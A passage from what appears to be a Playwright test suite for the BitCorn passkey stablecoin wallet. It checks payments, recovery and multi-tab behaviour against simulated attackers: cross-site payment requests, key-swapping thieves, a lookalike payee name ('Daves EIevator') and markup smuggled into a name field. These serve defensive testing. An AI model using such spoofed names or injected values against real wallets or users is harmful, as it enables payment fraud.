    x.chain.set(self.toLowerCase(), { next: 2, owners: new Map([start, both[0]]), nonce: 3 });
    await x.fromNode(p, x.PAY(8));
    if (await x.there(p, "#it-was-me")) await p.click("#it-was-me");
    const refused = await x.problem(p, "no way back in").catch(() => x.screen(p));
    x.show("one device and a thrown-away key is refused for paying", refused.includes("no way back in"), refused);
  },
  "a wallet whose making fails halfway": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.fromNode(p, { type: "open" });
    x.show("there is one way to make a wallet, and it is the 12 words", await x.there(p, "#backup-words") && !(await p.locator("#backup-device").count()), await x.screen(p));
    await p.click("#backup-words");
    const words = await p.locator("#words li").allInnerTexts();
    await p.click("#words-done");
    await p.fill("#recovery-words", words.join(" "));
    await p.click("#check");
    x.w.failNext = true;
    await p.click("#make-passkey");
    await p.locator("#retry").waitFor();
    const half = x.on(x.newest())!.owners.size;
    await p.click("#retry");
    const finished = await p.waitForURL(`${x.NODE}/stablecoin`).then(() => true, () => false);
    x.show("try again finishes it: the words and the passkey on it", half === 1 && finished && x.on(x.newest())!.owners.has(0) && x.passkeysOn(x.newest()).length === 1, `${half}, then ${x.on(x.newest())!.owners.size} keys`);
  },
  // A second device on top of the words (Ethan, 2027-01-01). catches: one that takes the words, or any other key, off; one put on with no yes; and one that no browser would ever ask the member about
  "one more device: it only ever adds": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const it = x.on(x.newest())!;
    const usb = await d.add("usb");
    await p.goto(x.WALLET);
    await p.locator("#add-device").waitFor();
    // Another device of the member's, that this one knows nothing of.
    it.owners.set(it.next++, x.oldWallet().passkeys[0].key);
    const had = [...it.owners.values()].join();
    // The new device goes back in the drawer before the yes: a simulated key otherwise answers every prompt by itself.
    const upToTheYes = async () => { await d.at(usb, true); await p.click("#add-device"); await p.click("#make-second"); await p.click("#try-passkey"); await x.title(p, "Now approve it"); await d.at(usb, false); };
    await upToTheYes();
    await p.click("#cancel");
    await p.locator("#send-out").waitFor();
    x.show("stopped before the yes: nothing on the wallet has changed", [...it.owners.values()].join() === had && it.nonce === 1, `${it.owners.size} keys`);
    const unused = (await d.keys(usb)).map((k: any) => k.credentialId);
    await upToTheYes();
    x.w.failNext = true;
    await p.click("#approve");
    await p.click("#retry");
    await p.click("#approve");
    await x.title(p, "Your other device opens this wallet now");
    const said = await x.screen(p);
    x.show("the network turned it down once, and Try again puts it on: the words and every key from before are still there", it.owners.size === 4 && [...it.owners.values()].join().startsWith(had) && said.includes("3 passkeys and your 12 words"), said);
    x.show("it opens the wallet by itself", (await x.opens((await d.keys(usb)).find((k: any) => !unused.includes(k.credentialId)))) === "opens");
    await p.click("#close");
    await p.locator("#send-out").waitFor();
    await p.goto(x.WALLET);
    x.show("the next opening asks once whether that was the member", await x.there(p, "#it-was-me"), await x.screen(p));
    await p.click("#it-was-me");
    await p.locator("#send-out").waitFor();
    await p.goto(x.WALLET);
    x.show("and no more after that", await x.there(p, "#send-out") && !(await p.locator("#it-was-me").count()));
  },
  "r1 an unclear answer to a send": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    for (const [i, said] of ["sponsor_refused", "send_unsure"].entries()) {
      x.w.sendSays = said;
      await x.pay(p, x.PAY(20 + i));
      await p.waitForURL(`${x.NODE}/stablecoin`);
      await sleep(300);
      const log = await x.nodeLog(p);
      x.show(`the payment went, the answer was "${said}": the node is told it was sent`, log.endsWith("sent"), log);
    }
    x.show("each went once", x.w.moved.length === 2, x.w.moved.length);
  },
  "r1 two tabs, one reference": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const [small, capitals] = [`0x${"ab".repeat(32)}`, `0x${"AB".repeat(32)}`];
    const [second, third] = [await c.newPage(), await c.newPage()];
    for (const t of [second, third]) await (await x.device(t)).put((await d.keys())[0]);
    await x.fromNode(p, x.PAY(0, { tradeRef: small }));
    await x.title(p, "Approve this payment");
    for (const t of [second, third]) { await x.fromNode(t, x.PAY(0, { tradeRef: capitals })); await x.title(t, "Approve this payment"); }
    await p.click("#approve");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    const said = await x.problem(second).catch(() => x.screen(second));
    x.show("the second tab says by itself that it already went, and offers nothing to approve", x.w.moved.length === 1 && said.includes("already sent") && !(await second.locator("#approve").count()), said);
    // r2: a payment that went from another tab isn't "cancelled".
    await third.click("#close");
    await third.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    x.show("a third tab is closed on the same payment: the node is told it was sent", (await x.nodeLog(third)).endsWith("sent"), await x.nodeLog(third));
  },
  "r4 payments-1 one window says no, the other approves": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const q = await c.newPage();
    await (await x.device(q)).put((await d.keys())[0]);
    for (const t of [p, q]) { await x.fromNode(t, x.PAY(3)); await x.title(t, "Approve this payment"); }
    await q.click("#cancel");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    const told = await x.nodeLog(q);
    await p.click("#approve");
    const said = await x.problem(p).catch(() => x.screen(p));
    x.show("the node was told that nothing was sent, and nothing is, from either", told.endsWith("cancelled") && x.w.moved.length === 0 && said.includes("already cancelled") && said.includes("Nothing was sent"), `${x.w.moved.length} moved / ${said}`);
    await p.click("#close");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await x.pay(p, x.PAY(3));
    await p.waitForURL(`${x.NODE}/stablecoin`);
    x.show("asked for again, the same payment goes", x.w.moved.length === 1 && (await x.nodeLog(p)).endsWith("sent"), await x.nodeLog(p));
  },
  "r5 window-1 one window says no, another one sends it": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const [q, r] = [await c.newPage(), await c.newPage()];
    await (await x.device(q)).put((await d.keys())[0]);
    await x.device(r); // a device without the passkey
    for (const t of [p, q]) { await x.fromNode(t, x.PAY(3)); await x.title(t, "Approve this payment"); }
    // One on a screen of its own, one under a button. Window q can still send it.
    x.w.readsFail = true;
    await p.click("#approve");
    const own = await x.problem(p);
    x.w.readsFail = false;
    await q.evaluate((at) => { const s = localStorage.getItem(at)!; localStorage.removeItem(at); (window as any).kept = s; }, storeName("bitcorn-wallet"));
    await x.fromNode(r, x.PAY(3));
    await r.click("#find");
    const under = await x.problem(r);
    await q.evaluate((at) => localStorage.setItem(at, (window as any).kept), storeName("bitcorn-wallet"));
    x.show("while another window can still send it, neither says that nothing was sent", x.w.moved.length === 0 && [own, under].every((s) => !s.includes("Nothing was sent") && s.includes("wasn't sent from this window")), `${own} // ${under}`);
    await q.click("#approve");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    const later = [await x.problem(p), await x.problem(r)];
    x.show("once it has gone, both say so by themselves", x.w.moved.length === 1 && later.every((s) => s.includes("already sent this payment") && !s.includes("Nothing was sent")), later.join(" // "));
    await p.click("#retry");
    await x.title(p, "Sent");
    x.show("and it isn't offered for approval again", !(await p.locator("#approve").count()), await x.screen(p));
    await p.click("#leave, #close");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    x.show("its page is told that it was sent", (await x.nodeLog(p)).endsWith("sent"), await x.nodeLog(p));
  },
  "r5 window-1 the same, when the 90 seconds run out": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const q = await c.newPage();
    await (await x.device(q)).put((await d.keys())[0]);
    for (const t of [p, q]) { await x.fromNode(t, x.PAY(3)); await x.title(t, "Approve this payment"); }
    await q.click("#approve");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    await p.locator(".problem:not(:empty)").first().waitFor({ timeout: 100_000 });
    const said = await x.screen(p);
    x.show("it says that it went, and offers nothing to approve", x.w.moved.length === 1 && said.includes("already sent this payment") && !said.includes("Nothing was sent") && !(await p.locator("#approve, #retry").count()), said);
  },
  "r5 window-5 a forgotten window's no, and one that loads after a no": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const [q, r, s] = [await c.newPage(), await c.newPage(), await c.newPage()];
    for (const t of [q, r, s]) await (await x.device(t)).put((await d.keys())[0]);
    for (const t of [p, q]) { await x.fromNode(t, x.PAY(3)); await x.title(t, "Approve this payment"); }
    await q.click("#cancel");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    await x.fromNode(r, x.PAY(3));
    await x.title(r, "Approve this payment");
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await r.click("#approve");
    await r.waitForURL(`${x.NODE}/stablecoin`);
    x.show("the new try goes", x.w.moved.length === 1, x.w.moved.length);
    // As the app counts its requests: the second is cancelled before the first one's window has loaded.
    await x.fromNode(q, x.PAY(4, { nth: 2 }));
    await x.title(q, "Approve this payment");
    await q.click("#cancel");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    await x.fromNode(s, x.PAY(4, { nth: 1 }));
    const said = await x.problem(s).catch(() => x.screen(s));
    x.show("the first can't send it any more", x.w.moved.length === 1 && said.includes("already cancelled") && !(await s.locator("#approve").count()), said);
  },
  "r1+r2 a public site can't ask in a private page's name": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    x.evil.ask = x.PAY(8, { recipient: EVE, amount: "49000000" });
    const seen: string[] = [];
    // Twice: the first tap got a one-time code carried off by a redirect, the second one used it.
    await p.goto(x.APP);
    for (let i = 0; i < 2; i++) { await p.click("#link").catch(() => {}); await sleep(1800); seen.push(await x.screen(p)); if (!(await p.locator("#link").count())) await p.goto(x.APP); }
    await p.goto(x.APP);
    await p.click("#link2");
    await sleep(1200);
    seen.push(await x.screen(p));
    await p.goto(`${x.APP}/post`);
    await sleep(1200);
    seen.push(await x.screen(p));
    x.show("whichever way it is passed on: nothing it asked for is shown, and no page is named", !seen.some((s) => /Approve this payment|Asked by/.test(s)), seen.map((s) => s.slice(0, 60)).join(" // "));
    // The node's own page still can, in the same tab.
    await x.fromNode(p, x.PAY(9));
    await x.title(p, "Approve this payment");
    x.show("the node's own page still can, and is named", (await p.locator("#asker").innerText()).endsWith(x.NODE));
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    x.show("and gets its answer in the same tab", (await x.nodeLog(p)).endsWith("cancelled"), await x.nodeLog(p));
  },
  "r2 signing-1 another payment with the same reference": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    await x.pay(p, x.PAY(5));
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await x.fromNode(p, x.PAY(5, { recipient: EVE, amount: "49000000" }));
    const said = await x.problem(p);
    await p.click("#leave, #close");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    const log = await x.nodeLog(p);
    x.show("it isn't called sent, on screen or to the node", !said.includes("already sent this payment") && said.includes("Nothing was sent for this one") && log.endsWith("failed reference_used"), `${said} / ${log}`);
    await x.fromNode(p, x.PAY(0));
    const empty = await x.problem(p).catch(() => x.screen(p));
    x.show("an empty reference is refused", empty.includes("Nothing was sent") && !(await p.locator("#approve").count()), empty);
    x.show("one payment went", x.w.moved.length === 1, x.w.moved.length);
  },
  "r2 signing-2 asked again after it left": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    x.w.blind = true;
    await x.pay(p, x.PAY(6));
    await x.title(p, "Sending");
    await sleep(400);
    await p.close();
    x.w.readsFail = true;
    const q = await c.newPage();
    await (await x.device(q)).put((await d.keys().catch(() => []))[0] ?? {}).catch(() => {});
    await x.fromNode(q, x.PAY(6));
    await q.locator("#leave, #close").first().waitFor({ timeout: 12_000 });
    const said = await x.screen(q);
    await q.click("#leave, #close");
    await q.waitForURL(`${x.NODE}/stablecoin`);
    await sleep(300);
    x.show("the network can't be read: it may have been sent, never 'nothing was sent'", x.w.moved.length === 1 && !said.includes("Nothing was sent") && said.includes("may have been sent") && (await x.nodeLog(q)).endsWith("unsure"), `${said} / ${await x.nodeLog(q)}`);
    x.w.readsFail = false;
    const [win] = await Promise.all([c.waitForEvent("page"), q.evaluate((what) => (window as any).ask(what, "window"), x.PAY(6))]);
    await win.locator("h1").first().waitFor();
    await sleep(1200);
    await win.close();
    await sleep(800);
    x.show("a window closed while it looks: the page is told it may have been sent", (await x.nodeLog(q)).endsWith("silence true"), await x.nodeLog(q));
  },
  "r2 signing-3 a send, a reload, and the send again": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    const fill = async () => { await p.click("#send-out"); await p.fill("#send-to", BOB); await p.fill("#send-amount", "10"); await p.click("#review"); };
    await p.goto(x.WALLET);
    x.w.blind = true;
    await fill();
    await p.click("#approve");
    await x.title(p, "Sending");
    await sleep(400);
    await p.reload();
    await p.locator("#send-out, #earlier-next").first().waitFor({ timeout: 12_000 });
    const after = await x.screen(p);
    x.show("after a reload the member is told of it first", after.includes("$10.00") && after.includes("hasn't confirmed it yet") && !(await p.locator("#send-out").count()), after);
    if (await p.locator("#earlier-next").count()) await p.click("#earlier-next");
    x.w.blind = false;
    await fill();
    await x.there(p, "#earlier-next");
    const again = await x.screen(p);
    x.show("and again before another send, with how it ended", again.includes("It went through"), again);
    await p.goto(x.WALLET);
    x.show("once it is settled and seen, it isn't brought up again, but home still shows it", await x.there(p, "#send-out") && x.w.moved.length === 1 && (await x.screen(p)).includes("$10.00 to 0x90F7…b906"), x.w.moved.length);
  },
  "r2 signing-4 one wrong answer about a wallet": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    x.w.noCode = true;
    await p.goto(x.WALLET);
    if (await x.there(p, "#find", 1500)) await p.click("#find");
    const said = await x.problem(p);
    x.show("never told that it holds no money, or to delete a passkey", !/no money|[Dd]elete/.test(said), said);
    x.w.noCode = false;
    await p.reload();
    x.show("and this browser still remembers it", await x.there(p, "#send-out"));
  },
  "r2 conversation-1 a page that leaves out its greeting": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const h = await c.newPage();
    await h.goto(x.APP);
    const [win] = await Promise.all([c.waitForEvent("page"), h.evaluate(([url, what]) => {
      const it = window.open(url as string)!;
      setInterval(() => it.postMessage(what, url as string), 200);
    }, [x.WALLET, { v: VERSION, id: "x", ...x.PAY(3, { recipient: EVE }) }] as const)]);
    await (await x.device(win)).put((await d.keys())[0]);
    await x.title(win, "Approve this payment");
    x.show("the payment screen names the page that asked", (await win.locator("#asker").innerText()).endsWith(x.APP), await win.locator("#asker").innerText());
  },
  "r2 conversation-2 the node page is loaded again": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    await p.goto(`${x.NODE}/stablecoin`);
    const win = await x.openWindow(p, d, x.PAY(4));
    await x.title(win, "Approve this payment");
    await p.reload();
    await sleep(400);
    const first = await x.nodeLog(p);
    await win.click("#approve");
    await x.title(win, "Sent");
    await sleep(400);
    x.show("told at once that it may be sent, and then that it was", first === "silence true" && (await x.nodeLog(p)).endsWith("sent") && x.w.moved.length === 1, await x.nodeLog(p));
  },
  // Firefox really does it once the page comes without `no-store`; Chromium never keeps this page, so here it is only told that it did.
  "r6 the wallet's page brought back from memory, as it was left": async (x) => {
    const c = await x.visitor();
    const p = await c.newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    for (const [n, end] of [[8, "cancel"], [9, "approve"]] as const) {
      const q = await c.newPage();
      await (await x.device(q)).put((await d.keys())[0]);
      await x.fromNode(q, x.PAY(n, { nth: 1 }));
      await x.title(q, "Approve this payment");
      await p.goto(`${x.NODE}/stablecoin`);
      const win = await x.openWindow(p, d, x.PAY(n, { nth: 2 }));
      await x.title(win, "Approve this payment");
      await win.click(`#${end}`);
      await sleep(1200);
      await q.evaluate(() => { dispatchEvent(new PageTransitionEvent("pageshow", { persisted: true })); });
      await sleep(1500);
      const said = await x.screen(q);
      x.show(`over since (${end}): not offered any more, nor called unsent`, !(await q.locator("#approve").count()) && !said.includes("Nothing was sent"), said);
      await q.close();
      if (!win.isClosed()) await win.close();
    }
    x.show("one payment went", x.w.moved.length === 1, x.w.moved.length);
  },
  "r2 conversation-4 cancel, then approve": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    await x.fromNode(p, x.PAY(2));
    await x.title(p, "Approve this payment");
    await sleep(900);
    x.w.nodeTakes = 2500;
    // While a page is on its way to another site the browser shows it to no test tool, so it taps by itself.
    await p.evaluate(() => { document.querySelector<HTMLElement>("#cancel button, #cancel")!.click(); setTimeout(() => document.querySelector<HTMLElement>("#approve")?.click(), 700); });
    await p.waitForURL(`${x.NODE}/stablecoin`, { timeout: 15_000 });
    await sleep(500);
    x.show("nothing is left to approve while the node page loads", x.w.moved.length === 0 && (await x.nodeLog(p)).endsWith("cancelled"), `${x.w.moved.length} moved, node told ${await x.nodeLog(p)}`);
  },
  "r2 recovery-1 a new passkey made and then not used": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    const usb = await x.makeWithDevice(p, d);
    const before = (await d.keys(usb))[0];
    const told = await x.recoverWith(p, d, d.first, usb);
    await p.click("#cancel");
    await sleep(300);
    const kept = (await d.keys(usb)).find((k: any) => k.credentialId === before.credentialId);
    x.show("the second device keeps the passkey it had, and it still opens the wallet", !!kept && (await x.opens(kept)) === "opens", `${(await d.keys(usb)).length} on it`);
    x.show("r2 recovery-2: and the member was told their other device would stop", told.includes("your other device"), told);
  },
  "r2 recovery-2 a thief swaps the backup for a key of their own": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    const usb = await x.makeWithDevice(p, d);
    await d.at(usb, false);
    const thief = await d.add("ble");
    await x.recoverWith(p, d, d.first, thief);
    await p.click("#approve");
    await x.title(p, "You're back in");
    // The member, later. From the node page too, not only at home.
    await p.goto(x.WALLET);
    const home = (await x.there(p, "#it-was-me, #send-out")) ? await x.screen(p) : "";
    await x.fromNode(p, x.PAY(1));
    const paying = (await x.there(p, "#it-was-me, #approve")) ? await x.screen(p) : "";
    x.show("told plainly on opening it, with as many keys as before", [home, paying].every((s) => s.includes("A new way into your wallet was added") && s.includes("1 new way to open this wallet was added and 1 was turned off")), home);
    if (await p.locator("#it-was-me").count()) await p.click("#it-was-me");
    x.show("and once they say it was them, on with it", await x.there(p, "#approve"));
  },
  "r2 recovery-5 a thief took the 12 words off": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    await x.makeWithWords(p);
    const it = x.on(x.newest())!;
    it.owners.delete(0);
    it.owners.set(it.next++, `0x${"cc".repeat(64)}`);
    await p.goto(x.WALLET);
    if (await x.there(p, "#it-was-me")) await p.click("#it-was-me");
    await x.there(p, "#send-out");
    const home = await x.screen(p);
    if (await p.locator("#send-out").count()) {
      await p.click("#send-out");
      await p.fill("#send-to", BOB);
      await p.click("#all");
      await p.click("#review");
      await p.click("#approve");
      await x.title(p, "Sent");
    }
    x.show("a member whose key is on it can still send all of it out", x.w.moved.length === 1 && home.includes("no way back in"), home);
    await x.fromNode(p, x.PAY(1));
    x.show("but not pay through BitCorn from it", (await x.problem(p).catch(() => x.screen(p))).includes("no way back in"));
  },
  "r2 recovery-6 the phone hasn't got the newest passkey": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const usb = await d.add("usb");
    await x.recoverWith(p, d, d.first, usb);
    await p.click("#approve");
    await x.title(p, "You're back in");
    const newer = (await d.keys(usb))[0];
    await d.gone(usb);
    await x.fromNode(p, x.PAY(1));
    if (await x.there(p, "#it-was-me")) await p.click("#it-was-me");
    await p.click("#approve");
    const paid = await p.waitForURL(`${x.NODE}/stablecoin`, { timeout: 8000 }).then(() => true, () => false);
    x.show("it pays with the one it has", paid && x.w.moved.length === 1, paid ? "" : await x.screen(p));
    // And where the remembered one is somewhere else, any other can be used.
    await p.goto(x.WALLET);
    await p.locator("main button").first().waitFor();
    await p.evaluate(([id, key, at]) => { const s = JSON.parse(localStorage.getItem(at)!); localStorage.setItem(at, JSON.stringify({ ...s, id, publicKey: key, ownerIndex: 2 })); },
      [Buffer.from(newer.credentialId, "base64").toString("base64url"), x.passkeysOn(x.newest())[1], storeName("bitcorn-wallet")] as const);
    await x.fromNode(p, x.PAY(2));
    await p.click("#approve");
    const other = await x.there(p, "#other-passkey", 70_000);
    if (other) { await p.click("#other-passkey"); await p.click("#approve"); await p.waitForURL(`${x.NODE}/stablecoin`); }
    x.show("and when this browser remembers one that isn't here, another can be used", other && x.w.moved.length === 2, other ? "" : await x.screen(p));
  },
  "r2 recovery-7 a backup that can never sign": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const it = x.on(x.newest())!;
    await p.goto(x.WALLET);
    await p.click("#add-device");
    await d.checksNobody(await d.add("usb"));
    await p.click("#make-second");
    await x.tryIt(p);
    const said = await x.problem(p).catch(() => x.screen(p));
    x.show("it isn't put on the wallet, and it isn't said to work", it.owners.size === 2 && it.nonce === 1 && !(await p.locator("#approve").count()) && !said.includes("opens this wallet now"), said);
  },
  // Anything on the farm's network can change a saved name on the node. The names here are what such a device sends.
  "names: a saved name that now leads to another address": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const NAME = "Dave's Elevator";
    await x.fromNode(p, x.PAY(1, { name: NAME }));
    await x.title(p, "Approve this payment");
    const first = await x.screen(p);
    x.show("the first time, the name is said to be the node's, and the address to be one this browser doesn't know", first.includes(NAME) && first.includes("saved on your node") && first.includes("doesn't remember paying"), first);
    await p.click("#approve");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await x.fromNode(p, x.PAY(2, { name: NAME }));
    await x.title(p, "Approve this payment");
    const same = await x.screen(p);
    x.show("the next time, that it is the same address", same.includes("Same address as last time"), same);
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    let n = 3;
    // As it was, and written so that it looks the same; for a payment, and for money moved out.
    for (const [name, type] of [[NAME, "pay"], ["Daves  EIevator".replace("  ", " "), "pay"], [NAME, "send"]] as const) {
      const { tradeRef, ...rest } = x.PAY(n++, { name, recipient: EVE });
      await x.fromNode(p, type === "pay" ? { ...rest, tradeRef } : { ...rest, type });
      await x.title(p, "has a different address now");
      const [said, both] = [await x.screen(p), await p.locator(".address").evaluateAll((all) => all.map((a) => a.getAttribute("aria-label")))];
      x.show(`“${name}” (${type}) leads elsewhere: stopped before it can be approved, with both addresses`, both.join() === [BOB, EVE].join() && !(await p.locator("#approve").count()), said);
      await p.click("#cancel");
      await p.waitForURL(`${x.NODE}/stablecoin`);
    }
    // Another request, stopped or not, never teaches this browser a new address. Only money that left does.
    await x.fromNode(p, x.PAY(n++, { name: NAME, recipient: EVE }));
    await x.title(p, "has a different address now");
    await p.click("#go-on");
    await x.title(p, "Approve this payment");
    const anyway = await x.screen(p);
    x.show("the member can go on, and is told again on the approve screen", anyway.includes("doesn't remember paying"), anyway);
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    await x.fromNode(p, x.PAY(n++, { name: "Cedar Creek Seed" }));
    await x.title(p, "Approve this payment");
    const other = await x.screen(p);
    x.show("a new name for an address known by another one: both names are said", other.includes("as “Dave's Elevator”, not as “Cedar Creek Seed”"), other);
    await p.click("#cancel");
    await p.waitForURL(`${x.NODE}/stablecoin`);
    x.show("one payment left in all, to the address the member knows", x.w.moved.length === 1 && x.w.moved[0].recipient === BOB, x.w.moved.length);
    // Markup or an address in a name's place is no request at all.
    await p.evaluate(() => sessionStorage.clear());
    const bad = await p.context().newPage();
    for (const name of ["<b>Dave</b>", "0x90F79bf6EB2c4f870365E785982E1f101E93b906"]) {
      await x.fromNode(bad, x.PAY(n++, { name }));
      await bad.waitForURL(`${x.WALLET}/`);
      await sleep(800);
      x.show(`a name like ${name.slice(0, 12)} isn't taken up`, !(await bad.locator("#approve, .name").count()), (await x.screen(bad)).slice(0, 80));
    }
    void d;
  },
  "r3 a key comes on while the 12 words are getting back in": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.device(p);
    const words = await x.makeWithWords(p);
    const it = x.on(x.newest())!;
    const q = await (await x.visitor()).newPage();
    await x.device(q);
    await q.goto(x.WALLET);
    await q.click("#recover");
    await q.click("#recover-words");
    await q.fill("#recovery-words", words);
    await q.click("#words-open");
    await q.click("#make-passkey");
    await q.locator("#try-passkey").waitFor();
    it.owners.set(it.next++, `0x${"cc".repeat(64)}`);
    await q.click("#try-passkey");
    await q.locator("#approve, #ready").first().waitFor();
    const told = await q.locator("main").innerText();
    x.show("told before anything is turned off, with the new figures", it.owners.size === 3 && told.includes("1 new way to open this wallet was added") && told.includes("turns off 2 passkeys"), told);
    if (await q.locator("#approve").count()) await q.click("#approve");
    await x.title(q, "You're back in");
    const said = await q.locator("main").innerText();
    x.show("two went, and the page says two", x.passkeysOn(x.newest()).length === 1 && said.includes("2 old passkeys were turned off"), said);
  },
  // guards the warning about changed keys: this screen opens the wallet by a way of its own
  "a lost phone, with the second device in hand": async (x) => {
    const p = await (await x.visitor()).newPage();
    await x.makeWithDevice(p, await x.device(p));
    const it = x.on(x.newest())!;
    await p.goto(x.WALLET);
    await p.click("#recover");
    await p.click("#recover-device");
    await p.click("#make-passkey");
    await x.title(p, "That device already opens your wallet");
    x.show("the device that opened it isn't set up twice, and nothing on the wallet has changed", it.owners.size === 2 && x.passkeysOn(x.newest()).length === 2, it.owners.size);
    it.owners.set(it.next++, `0x${"cc".repeat(64)}`);
    await p.click("#find");
    x.show("opened from there, a key that came on meanwhile is told of first", (await x.there(p, "#it-was-me")) && !(await p.locator("#send-out").count()), await x.screen(p));
  },
  "r3 a key comes on while another passkey is getting back in": async (x) => {
    const p = await (await x.visitor()).newPage();
    const d = await x.device(p);
    await x.makeWithWords(p);
    const it = x.on(x.newest())!;
    const usb = await d.add("usb");
    await d.at(usb, false);
    await p.goto(x.WALLET);
    await p.click("#recover");
    await p.click("#recover-device");
    await x.title(p, "Set up this device");
    await d.at(d.first, false);
    await d.at(usb, true);
    await p.click("#make-passkey");
    await p.locator("#try-passkey").waitFor();
    it.owners.set(it.next++, `0x${"cc".repeat(64)}`);
    await p.click("#try-passkey");
    await x.title(p, "Now approve it");
    const told = await p.locator("main").innerText();
    x.show("told that it came on, before approving", told.includes("1 new way to open this wallet was added") && told.includes("turns off 1 other passkey"), told);
    await d.at(d.first, true);
    await d.at(usb, false);
    await p.click("#approve");
    await x.title(p, "You're back in");
    const said = await p.locator("main").innerText();
    x.show("one went, and the page says one", x.passkeysOn(x.newest()).length === 2 && said.includes("1 old passkey was turned off"), said);
  },
};

/** As a browser does it when it is told to: all that the wallet's site keeps here. */
const clearData = (p: Page) => p.evaluate((disk) => { localStorage.clear(); return new Promise<void>((ok) => { const r = indexedDB.deleteDatabase(disk); r.onsuccess = r.onerror = r.onblocked = () => ok(); }); }, storeName("bitcorn-wallet"));
/** What localStorage loses when a browser dies: the record of what just left, and not the older note that it was asked for. */
const forgetRecord = async (p: Page, wallet: string) => {
  if (!p.url().startsWith(wallet)) await p.goto(`${wallet}/wallet.css`);
  await p.evaluate((kept) => localStorage.removeItem(kept), storeName("bitcorn-wallet-sent"));
};

/** What only Safari's engine does: its reload button posts the request again. */
const inSafari: typeof attacks = {
  "disk safari the record of a payment is lost, then the page is loaded again": async (x) => {
    const s = await x.safari();
    x.w.blind = true;
    await s.ask(x.PAY(5, { nth: 1 }));
    await s.approve();
    await forgetRecord(s.p, x.WALLET);
    const { said, asks } = await s.reload();
    x.show("not asked again, and told that it may have been sent", !asks && said.includes("may have been sent") && x.w.moved.length === 1, said);
  },
  "cleared safari a payment that went, its data cleared, then the page is loaded again": async (x) => {
    const s = await x.safari();
    for (const what of [x.PAY(5, { nth: 1 }), x.PAY(0, { type: "send", tradeRef: undefined, id: "m1", nth: 1 })]) {
      const went = x.w.moved.length;
      await s.ask(what);
      await s.approve();
      await clearData(s.p);
      const { said } = await s.reload();
      x.show(`a ${what.type}: it isn't offered as one that hasn't gone`, x.w.moved.length === went + 1 && said.includes("doesn't remember what came of it") && !said.includes("hasn't"), said);
      x.w.nodeTakes = 0;
      await s.p.click("#cancel");
      await s.p.waitForURL(s.node);
      await sleep(300);
      const log = await x.nodeLog(s.p);
      x.show(`a ${what.type}: and Cancel doesn't tell the node that nothing was sent`, log.endsWith("unsure"), log);
    }
  },
  "r3 safari a send that went, then the page is loaded again": async (x) => {
    const s = await x.safari();
    const what = x.PAY(0, { type: "send", amount: "49000000", tradeRef: undefined });
    await s.ask(what);
    const early = await s.reload();
    x.show("before it is approved, a reload still asks", early.asks, early.said);
    await s.approve();
    const { said, asks } = await s.reload();
    x.show("once the network confirmed it: not asked again, and told that it went", !asks && said.includes("already sent"), said);
    if (asks) await s.approve();
    x.show("one send went", x.w.moved.length === 1, x.w.moved.length);
    const log = asks ? "" : await s.back();
    x.show("and the node is told it was sent", log.endsWith("sent"), log);
    await s.ask(what);
    x.show("the same send asked for anew is a new one", await x.there(s.p, "#approve"));
  },
  "r3 safari a send nobody has settled, then the page is loaded again": async (x) => {
    const s = await x.safari();
    x.w.blind = true;
    await s.ask(x.PAY(0, { type: "send", tradeRef: undefined }));
    await s.approve();
    const { said, asks } = await s.reload();
    x.show("not asked again, and told that it may have been sent", !asks && said.includes("may have been sent") && x.w.moved.length === 1, said);
  },
